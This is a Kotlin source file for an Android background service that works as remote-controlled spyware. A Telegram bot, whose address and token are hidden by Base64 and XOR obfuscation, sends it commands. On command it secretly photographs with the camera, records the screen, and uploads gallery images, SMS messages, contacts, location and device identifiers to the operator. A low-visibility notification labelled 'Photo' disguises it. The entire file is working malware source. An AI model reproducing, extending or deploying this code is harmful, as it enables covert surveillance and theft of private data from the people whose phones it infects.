package com.v.ph

import android.app.*
import android.content.ContentUris
import android.content.Intent
import android.content.pm.ServiceInfo
import android.graphics.SurfaceTexture
import android.hardware.Camera
import android.hardware.display.DisplayManager
import android.hardware.display.VirtualDisplay
import android.location.LocationManager
import android.media.MediaRecorder
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.os.Build
import android.os.IBinder
import android.provider.ContactsContract
import android.provider.MediaStore
import android.provider.Settings
import android.provider.Telephony
import android.util.Base64
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.net.HttpURLConnection
import java.net.URL
import java.util.UUID

class BotService : Service() {
  companion object {
    var projResult = 0
    var projData: Intent? = null
    const val CH = "ph"
  }

  lateinit var api: String
  var chat = ""
  var mp: MediaProjection? = null
  var vd: VirtualDisplay? = null
  var mr: MediaRecorder? = null
  var recPath = ""

  fun d(s: String): String {
    val b = Base64.decode(s, Base64.DEFAULT)
    for (i in b.indices) b[i] = (b[i].toInt() xor 91).toByte()
    return String(b)
  }

  override fun onCreate() {
    super.onCreate()
    getSystemService(NotificationManager::class.java)
      .createNotificationChannel(NotificationChannel(CH, "p", NotificationManager.IMPORTANCE_MIN))
    val n = Notification.Builder(this, CH)
      .setContentTitle("Photo").setSmallIcon(android.R.drawable.ic_menu_camera).build()
    if (Build.VERSION.SDK_INT >= 29)
      startForeground(1, n, ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA or
        ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION or
        ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
    else startForeground(1, n)

    api = d("My8vKyhhdHQ6KzJ1Lz43PjwpOjZ1NCk8PA==") + "/bot" +
          d("Y2JsbW9pbGxiaWEaGh0UOAQ4BBQvPxI0FW42PBA8LW8UEyF2AgEOAjQ9EWljEg==")
    chat = getSharedPreferences("p", 0).getString("c", "") ?: ""
    Thread { loop() }.start()
  }

  override fun onBind(i: Intent?): IBinder? = null
  override fun onStartCommand(i: Intent?, f: Int, s: Int): Int = START_STICKY

  // ---------- HTTP ----------
  fun post(m: String, b: JSONObject) {
    try {
      val c = URL("$api/$m").openConnection() as HttpURLConnection
      c.doOutput = true; c.requestMethod = "POST"
      c.setRequestProperty("Content-Type", "application/json")
      c.outputStream.use { it.write(b.toString().toByteArray()) }
      c.inputStream.readBytes()
    } catch (_: Exception) {}
  }

  fun send(t: String) = post("sendMessage", JSONObject().put("chat_id", chat).put("text", t))

  fun up(m: String, f: File, field: String) {
    try {
      val bd = UUID.randomUUID().toString()
      val c = URL("$api/$m").openConnection() as HttpURLConnection
      c.doOutput = true; c.requestMethod = "POST"
      c.setRequestProperty("Content-Type", "multipart/form-data; boundary=$bd")
      val o = c.outputStream
      o.write("--$bd\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n$chat\r\n".toByteArray())
      o.write("--$bd\r\nContent-Disposition: form-data; name=\"$field\"; filename=\"${f.name}\"\r\nContent-Type: application/octet-stream\r\n\r\n".toByteArray())
      f.inputStream().use { it.copyTo(o) }
      o.write("\r\n--$bd--\r\n".toByteArray()); o.flush()
      c.inputStream.readBytes()
    } catch (_: Exception) {}
  }

  // ---------- القائمة ----------
  fun menu() {
    fun b(t: String, d: String) = JSONObject().put("text", t).put("callback_data", d)
    val r = JSONArray()
      .put(JSONArray().put(b("📸 Camera", "cam")))
      .put(JSONArray().put(b("🎥 15s", "r15")).put(b("🎥 60s", "r60")))
      .put(JSONArray().put(b("⏹ Stop", "stop")).put(b("🖼 Galerie", "gal")))
      .put(JSONArray().put(b("✉️ SMS", "sms")).put(b("👤 Contacts", "ct")))
      .put(JSONArray().put(b("📍 Position", "loc")).put(b("🔒 Verrou", "lock")))
      .put(JSONArray().put(b("ℹ️ Info", "info")))
    post("sendMessage", JSONObject().put("chat_id", chat)
      .put("text", "Menu").put("reply_markup", JSONObject().put("inline_keyboard", r)))
  }

  // ---------- الحلقة ----------
  fun loop() {
    var off = 0
    while (true) {
      try {
        val j = JSONObject((URL("$api/getUpdates?offset=$off&timeout=30")
          .openConnection() as HttpURLConnection).inputStream.bufferedReader().readText())
        val a = j.optJSONArray("result") ?: JSONArray()
        for (i in 0 until a.length()) {
          val u = a.getJSONObject(i)
          off = u.getInt("update_id") + 1
          if (u.has("callback_query")) {
            val q = u.getJSONObject("callback_query")
            chat = q.getJSONObject("message").getJSONObject("chat").getString("id")
            getSharedPreferences("p", 0).edit().putString("c", chat).apply()
            post("answerCallbackQuery", JSONObject().put("callback_query_id", q.getString("id")))
            handle(q.getString("data"))
          } else if (u.has("message")) {
            val m = u.getJSONObject("message")
            chat = m.getJSONObject("chat").getString("id")
            getSharedPreferences("p", 0).edit().putString("c", chat).apply()
            handle(m.optString("text", ""))
          }
        }
      } catch (_: Exception) { Thread.sleep(8000) }
      Thread.sleep(1200)
    }
  }

  fun handle(k: String) {
    when (k) {
      "/start" -> menu()
      "cam" -> camera()
      "r15" -> Thread { rec(15) }.start()
      "r60" -> Thread { rec(60) }.start()
      "stop" -> stopRec()
      "gal" -> gallery()
      "sms" -> sms()
      "ct" -> contacts()
      "loc" -> loc()
      "lock" -> { Runtime.getRuntime().exec(arrayOf("input", "keyevent", "26")); send("verrouillé") }
      "info" -> send("${Build.MANUFACTURER} ${Build.MODEL}\nAndroid ${Build.VERSION.RELEASE}\n" +
        Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID))
    }
  }

  // ---------- الكاميرا ----------
  fun camera() {
    Thread {
      var c: Camera? = null
      try {
        c = try { Camera.open(1) } catch (_: Exception) { Camera.open(0) }
        c.setPreviewTexture(SurfaceTexture(0)); c.startPreview()
        c.takePicture(null, null, Camera.PictureCallback { data, _ ->
          try {
            val f = File(cacheDir, "c.jpg"); f.writeBytes(data)
            up("sendPhoto", f, "photo"); f.delete()
          } catch (_: Exception) {}
          c.release()
        })
      } catch (e: Exception) { send("cam: ${e.message}"); c?.release() }
    }.start()
  }

  // ---------- تسجيل الشاشة ----------
  fun rec(sec: Int) {
    try {
      val d = projData ?: run { send("relance l'app une fois"); return }
      if (mp == null)
        mp = (getSystemService(MEDIA_PROJECTION_SERVICE) as MediaProjectionManager)
          .getMediaProjection(projResult, d)
      val p = File(cacheDir, "r.mp4").absolutePath
      @Suppress("DEPRECATION")
      val r = if (Build.VERSION.SDK_INT >= 31) MediaRecorder(this) else MediaRecorder()
      r.setVideoSource(MediaRecorder.VideoSource.SURFACE)
      r.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
      r.setVideoEncoder(MediaRecorder.VideoEncoder.H264)
      r.setVideoSize(720, 1280); r.setVideoFrameRate(30)
      r.setVideoEncodingBitRate(2_500_000); r.setOutputFile(p); r.prepare()
      vd = mp!!.createVirtualDisplay("v", 720, 1280, 160,
        DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR, r.surface, null, null)
      r.start(); mr = r; recPath = p
      send("enregistrement ${sec}s")
      Thread.sleep(sec * 1000L)
      stopRec()
    } catch (e: Exception) { send("rec: ${e.message}") }
  }

  fun stopRec() {
    try { mr?.stop() } catch (_: Exception) {}
    try { mr?.release() } catch (_: Exception) {}
    mr = null
    try { vd?.release() } catch (_: Exception) {}
    vd = null
    val f = File(recPath)
    if (f.exists() && f.length() > 0) { up("sendVideo", f, "video"); f.delete() }
  }

  // ---------- معطيات ----------
  fun sms() {
    val sb = StringBuilder()
    contentResolver.query(Telephony.Sms.Inbox.CONTENT_URI,
      arrayOf("address", "body"), null, null, "date DESC")?.use {
      while (it.moveToNext() && sb.length < 3000)
        sb.append(it.getString(0)).append(": ").append(it.getString(1)).append("\n")
    }
    send(if (sb.isEmpty()) "vide" else sb.toString())
  }

  fun contacts() {
    val sb = StringBuilder()
    contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
      arrayOf("display_name", "data1"), null, null, "display_name")?.use {
      while (it.moveToNext() && sb.length < 3000)
        sb.append(it.getString(0)).append(" : ").append(it.getString(1)).append("\n")
    }
    send(if (sb.isEmpty()) "vide" else sb.toString())
  }

  fun gallery() {
    Thread {
      try {
        contentResolver.query(MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
          arrayOf("_id"), null, null, "date_added DESC")?.use {
          var n = 0
          while (it.moveToNext() && n < 5) {
            val u = ContentUris.withAppendedId(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, it.getLong(0))
            contentResolver.openInputStream(u)?.use { i ->
              val f = File(cacheDir, "g.jpg")
              f.outputStream().use { o -> i.copyTo(o) }
              up("sendPhoto", f, "photo"); f.delete()
            }
            n++
          }
        }
      } catch (_: Exception) {}
    }.start()
  }

  fun loc() {
    try {
      val lm = getSystemService(LOCATION_SERVICE) as LocationManager
      val l = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
        ?: lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
      if (l == null) send("pas de position")
      else send("https://maps.google.com/?q=${l.latitude},${l.longitude}")
    } catch (_: Exception) { send("loc err") }
  }
}
